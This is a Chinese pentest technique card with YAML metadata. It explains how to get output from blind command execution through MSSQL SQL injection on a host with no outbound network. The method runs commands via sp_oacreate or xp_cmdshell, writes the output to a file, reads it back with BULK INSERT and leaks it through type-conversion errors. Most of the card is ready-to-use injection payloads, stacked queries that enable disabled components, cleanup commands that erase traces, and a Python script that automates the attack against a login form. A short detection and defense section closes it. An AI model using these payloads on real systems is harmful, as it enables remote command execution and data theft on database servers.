---
id: web-generic-sqli-mssql-noecho-command-output-bulkinsert-readback
title: MSSQL 无回显不出网盲执行回读：sp_oacreate/xp_cmdshell 输出重定向到文件 + BULK INSERT 导入表 + 注入查询外带
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-noecho-command-output-bulkinsert-readback
aliases:
- MSSQL 无回显命令执行
- sp_oacreate 回显
- BULK INSERT 命令回显
- 站库分离命令执行回显
- 不出网盲执行
- xp_cmdshell 结果写文件读回
tags:
- mssql
- sql-injection
- blind
- sp-oacreate
- xp-cmdshell
- bulk-insert
- no-egress
- command-execution
- file-readback
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V838
  verified_at: '2026-11-16T01:43:02+08:00'
  notes: 已对照原文（xz.aliyun.com/news/10453）与28张图（含 crop_terminator 裁剪图）逐张核对：图13/14 @@servername=SEVER1016、host_name()=BACKSQL 证实站库分离；图10 sp_makewebtask 不存在；图11/12 备份写 aspx 报找不到路径、写 C 盘无报错；图15/16 xp_cmdshell 存在性 Bool 判断均报『在位置 0 处没有任何行』；图17 时间盲注 5109ms；图18『组件已作为此服务器安全配置的一部分而被关闭』；图20 sp_oacreate wscript.shell 执行 whoami>c:\1.txt；图21/06 bulk insert 报 testa 已存在（06 图可见 fieldterminator='n',ROWTERMINATOR='nn' 请求包，卡片已按原文记录并注明实际需按行结束符调整）；图22 FOR XML PATH 触发 nvarchar 转 int 报错回显 whoami 结果；图23 清表报不存在；图24 Python 自动化脚本（sp_oacreate/回读/drop/del 四 payload）；图25 ipconfig 回显；图26 错误代码 32 文件占用；图27/28『将截断字符串或二进制数据』与 findstr 过滤 LISTENING 回显。卡内原理/步骤/PoC/边界（不出网、无回显、站库分离、组件关闭提示、BULK INSERT 与错误外带）均与原文一致。注：content.md 第37行 img/06 位置疑似与截图内容错位（06.jpg 实为 bulk insert 重复建表报错），不影响卡片结论。dedup top 候选（for /r 路径发现、CLR BULK INSERT、dnslog OOB、备份写马）均 related/new，非同链；dup-scan 无涉及 pair。原文仅给目标环境 MSSQL 2012 dbo 权限，未给受影响版本，未设 affected_versions。未验证点：未在真实 MSSQL 复跑。卡片未修改。
---

## 一句话结论

MSSQL 注入点无回显、数据库主机又不出网（ping/dnslog/certutil 均无回包）时，可先用 `sp_oacreate`+`sp_oamethod`（或 `xp_cmdshell`）执行命令并把输出重定向到数据库主机本地文件，再用 `BULK INSERT` 把文件导入临时表，最后借注入点的报错/查询把表内容带出来（如 `FOR XML PATH('')` 触发类型转换错误回显），形成「命令执行结果写入文件 → 数据库读文件 → 注入外带」的盲回显通道；站库分离、无法写 WebShell 时同样适用。

## 原理

- **站库分离与无回显**：先确认数据库是否独立于 Web 主机（`@@servername`、`host_name` 与 Web 主机名不一致），此时向数据库主机写 WebShell 没有 Web 服务解析；同时注入点错误页统一、数据库主机不能出网，DNS/HTTP 外带都不可用，常规 OOB 手段失效。
- **命令执行落盘**：`sp_oacreate 'wscript.shell'` 创建 COM 对象，`sp_oamethod @shell,'run',null,'c:\windows\system32\cmd.exe /c whoami > c:\1.txt'` 执行命令并把 stdout 重定向到本地文件；`xp_cmdshell 'whoami > c:\2.txt'` 是等价替代。前提是 `Ole Automation Procedures` 或 `xp_cmdshell` 已启用/可启用，且服务账户对目标目录可写。
- **能否执行先判断**：当错误页对所有扩展返回同一报错时，Bool 判断失效，可用时间盲注 `if(select count(*) from master.dbo.sysobjects where xtype='x' and name='xp_cmdshell')=1 waitfor delay '0:0:5'--`；若直接执行已存在但被关闭的组件，报错会明确提示「组件已作为此服务器安全配置的一部分而被关闭」。
- **BULK INSERT 读回**：`BULK INSERT` 由数据库服务进程读取本地文件并插入表，不需要外网或即席查询；`create table testa(line text)` 后用 `bulk insert testa from 'c:\1.txt' with (fieldterminator='n', ROWTERMINATOR='nn')` 把命令输出读入表。
- **注入外带**：`and 1=(select top 1 * from GJGW..testa FOR XML PATH(''))--` 把表内容拼成 nvarchar，与整数比较时触发「将 nvarchar 值 '...' 转换成数据类型 int 时失败」，错误页即回显命令输出；`FOR XML PATH('')` 可把多行拼成一段。
- **清理**：`drop table testa`，并用 `sp_oacreate 'wscript.shell'` 执行 `cmd /c del c:\1.txt` 删除回显文件，减少痕迹。
- **常见坑**：命令未执行完就 BULK INSERT 会报「无法打开文件…操作系统错误代码 32（另一个程序正在使用此文件）」；`text` 字段对超长/二进制输出会报「将截断字符串或二进制数据」，可用 `findstr` 过滤所需文本，或改用更宽字段/分段读取。

## 触发条件

- 存在可堆叠执行的 MSSQL 注入点，当前账户为 `dbo`/`sysadmin`（或具备执行 `sp_oacreate`/`xp_cmdshell` 与建表权限）。
- `Ole Automation Procedures` 或 `xp_cmdshell` 已启用，或当前权限可 `sp_configure` 开启。
- SQL Server 服务账户对某个目录可写（如 `C:\`、`C:\Windows\Temp`）。
- 注入点错误页可返回数据库类型转换错误（原文为 ASP.NET 黄页），或存在其他能把表内容带出的查询通道。
- 数据库主机不出网，无法用 DNS/HTTP OOB；站库分离时写 WebShell 不可用。

## 利用步骤

1. 确认站库分离：`and 1=@@servername--`、`and 1=host_name()--` 或在报错中观察值，与 Web 主机名对比。
2. 判断命令执行组件：时间盲注 `';if(select count(*) from master.dbo.sysobjects where xtype='x' and name='xp_cmdshell')=1 waitfor delay '0:0:5'--`；或直接执行观察「组件已关闭」报错。
3. 开启组件（如需）：`;exec sp_configure 'show advanced options',1;RECONFIGURE;exec sp_configure 'Ole Automation Procedures',1;RECONFIGURE;--`（或 `xp_cmdshell`）。
4. 执行命令并重定向：
   `;declare @shell int exec sp_oacreate 'wscript.shell',@shell output exec sp_oamethod @shell,'run',null,'c:\windows\system32\cmd.exe /c "whoami > c:\1.txt"'--`
   或 `;exec master..xp_cmdshell 'whoami > c:\2.txt'--`。
5. 等待命令完成后建表并读回：
   `;create table testa(line text);bulk insert testa from 'c:\1.txt' with (fieldterminator='n',ROWTERMINATOR='nn');--`
6. 通过注入查询外带：`and 1=(select top 1 * from 当前库..testa FOR XML PATH(''))--`，错误页显示命令输出。
7. 清理：`;drop table testa--`，`;declare @shell int exec sp_oacreate 'wscript.shell',@shell output exec sp_oamethod @shell,'run',null,'c:\windows\system32\cmd.exe /c del c:\1.txt'--`。

## PoC

```sql
-- 1) 站库分离判断（报错/布尔均可）
and 1=@@servername--
and 1=host_name()--

-- 2) 时间盲注判断 xp_cmdshell 是否存在
';if(select count(*) from master.dbo.sysobjects where xtype='x' and name='xp_cmdshell')=1 waitfor delay '0:0:5'--

-- 3) sp_oacreate 执行命令并写文件
;declare @shell int exec sp_oacreate 'wscript.shell',@shell output
exec sp_oamethod @shell,'run',null,'c:\windows\system32\cmd.exe /c "whoami > c:\1.txt"'--

-- 4) BULK INSERT 读回（原文请求包写法；实际按行结束符调整终止符）
;create table testa(line text);
bulk insert testa from 'c:\1.txt' with (fieldterminator='n',ROWTERMINATOR='nn');--

-- 5) FOR XML PATH 拼接并触发 int 转换错误回显
and 1=(select top 1 * from 当前库..testa FOR XML PATH(''))--

-- 6) 清理
;drop table testa--
;declare @shell int exec sp_oacreate 'wscript.shell',@shell output
exec sp_oamethod @shell,'run',null,'c:\windows\system32\cmd.exe /c del c:\1.txt'--
```

```python
# 自动化骨架：每个 payload 单独 POST，按错误页/延时判断结果
import requests, time
def send(sql):
    r = requests.post(URL, data={"UserName": "test'%s" % sql, "Password": "x"}, timeout=15)
    return r.text
def run_cmd(cmd):
    send(';declare @shell int exec sp_oacreate \'wscript.shell\',@shell output exec sp_oamethod @shell,\'run\',null,\'c:\\windows\\system32\\cmd.exe /c "%s > c:\\1.txt"\'--' % cmd)
    time.sleep(2)
    send(';create table testa(line text);bulk insert testa from \'c:\\1.txt\' with (fieldterminator=\'n\',ROWTERMINATOR=\'nn\');--')
    return send("and 1=(select top 1 * from 当前库..testa FOR XML PATH(''))--")
```

说明：原文用 `whoami`、`ipconfig`、`netstat -ano` 验证，错误页均回显了对应输出；`bulk insert` 的终止符在原文请求包中显示为 `'n'`/`'nn'`，实际复现时应按命令输出文件的行结束符设置，否则字段可能被错误切分。

## 变体与关联

- [[pentest-privilege-escalation-mssql-clr-managed-csharp-bulkinsert-echo]]：同样用「写文件 + BULK INSERT 读回」取输出，但该卡在 `xp_cmdshell`/`Process.Start` 被 AV 拦截时改用 CLR 纯托管代码；本卡是 `sp_oacreate`/`xp_cmdshell` 命令执行 + 注入错误外带，触发条件与 PoC 明显不同。
- [[web-generic-sqli-mssql-openrowset-bulk-arbitrary-file-read]]：同样利用数据库进程读本地文件，但该卡用 `OPENROWSET(BULK...)` 直接读任意文件；本卡是把命令输出先落盘再 `BULK INSERT` 入表并借注入回显。
- [[web-generic-sqli-mssql-stacked-xp-cmdshell]]：堆叠注入打通命令执行的基础利用；本卡补充无回显/不出网时的结果回读。
- 变体（执行组件）：`sp_oacreate` 可换 `xp_cmdshell`、CLR、Agent 作业、外部脚本；命令可换成 `ipconfig`、`netstat`、`tasklist` 等侦察命令。
- 变体（回显通道）：`FOR XML PATH('')` 外，可用 `openrowset`、临时表 + 联合查询、报错函数（`convert(int,...)`）或布尔/时间盲注逐字符读取。
- 边界：数据库主机出网时优先 OOB（dnslog/HTTP）更省事；组件被策略禁用、服务账户无写权限、错误页不回显、BULK INSERT 权限不足或文件被占用时失败；二进制输出会被截断。

## 检测与防御

- **检测**：SQL 审计中出现 `sp_oacreate`、`sp_oamethod`、`xp_cmdshell`、`BULK INSERT`、`FOR XML PATH` 组合；数据库服务进程对临时文件/根目录的写入与读取；同一会话出现建表→BULK INSERT→查询→删表的短生命周期行为；Web 错误页出现「将 nvarchar 值 … 转换成数据类型 int 时失败」等异常转换信息。
- **防御**：禁用 `Ole Automation Procedures` 与 `xp_cmdshell` 并用策略锁定；数据库服务账户最小权限、禁止写系统目录；消除 SQL 注入（参数化）；关闭详细错误页，统一返回通用错误；审计 `sp_configure` 变更与临时表创建。
